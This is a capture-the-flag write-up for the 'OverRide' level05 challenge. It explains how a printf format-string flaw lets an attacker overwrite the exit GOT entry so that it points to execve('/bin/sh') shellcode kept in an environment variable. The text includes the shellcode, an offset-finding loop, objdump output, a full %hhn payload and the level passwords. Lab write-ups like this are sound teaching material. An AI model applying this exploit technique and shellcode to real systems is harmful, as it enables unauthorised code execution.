## Access for level05
```
3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
```

## Explanation
The program uses our input as the first argument (format string) of printf. Also the while loop only alter the uppercase characters inside the buffer.
Let use the format string venerability to change the PLT address of exit to out shell code. 

## Exploitation

### Exporting the shell code

```
export SHELLCODE=`python -c 'print "\x90" * 800 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80"'`

(gdb) x/40wx *environ

Let's pick 0xffffd54e who is located in the middle of the nops instructions. Transforme it into little endian `\x4e\xd5\xff\xff`
```

### Find the offset

```
level05@OverRide:~$ for i in {1..50}; do   python -c "print '%$i\$paaabbbbcccc $i'" | ./level05; done
0x64aaabbbbcccc 1
0xf7fcfac0aaabbbbcccc 2
(nil)aaabbbbcccc 3
(nil)aaabbbbcccc 4
(nil)aaabbbbcccc 5
(nil)aaabbbbcccc 6
0xffffffffaaabbbbcccc 7
0xffffd2f4aaabbbbcccc 8
0xf7fdb000aaabbbbcccc 9
0x24303125aaabbbbcccc 10
0x61616170aaabbbbcccc 11
0x62626262aaabbbbcccc 12
0x63636363aaabbbbcccc 13
0xa343120aaabbbbcccc 14
```

The offset is 11

### Address of exit

```
level05@OverRide:~$ objdump -R level05 

level05:     file format elf32-i386

DYNAMIC RELOCATION RECORDS
OFFSET   TYPE              VALUE 
080497c4 R_386_GLOB_DAT    __gmon_start__
080497f0 R_386_COPY        stdin
080497d4 R_386_JUMP_SLOT   printf
080497d8 R_386_JUMP_SLOT   fgets
080497dc R_386_JUMP_SLOT   __gmon_start__
080497e0 R_386_JUMP_SLOT   exit
080497e4 R_386_JUMP_SLOT   __libc_start_main
```

### Construct the payload

```
Need to store 0xffffd54e in 0x080497e0 address

16 bytes already written (four addresses)
78 - 16 = 62      write 62  for (1st byte) to store 0x4e=78  into 080497e0
213 - 78 = 135    write 135 for (2sd byte) to store 0xd5=213 into 080497e1
255 - 213 = 42    write 42  for (3th byte) to store 0xff=255 into 080497e2
255 - 255 = 0     write 0   for (4th byte) to store 0xff=255 into 080497e3

(python -c 'print "\xe0\x97\x04\x08" + "\xe1\x97\x04\x08" + "\xe2\x97\x04\x08" + "\xe3\x97\x04\x08" + "%4$.62d" + "%10$hhn" + "%4$.135d" + "%11$hhn" + "%4$.42d" + "%12$hhn" + "%13$hhn"'; cat) | ./level05

%4$ used to get 0 instead of random values
```

## Flag for level06
```
Level Pass: h4GtNnaMs2kZFN92ymTr2DcJHAzMfzLW25Ep59mq
```
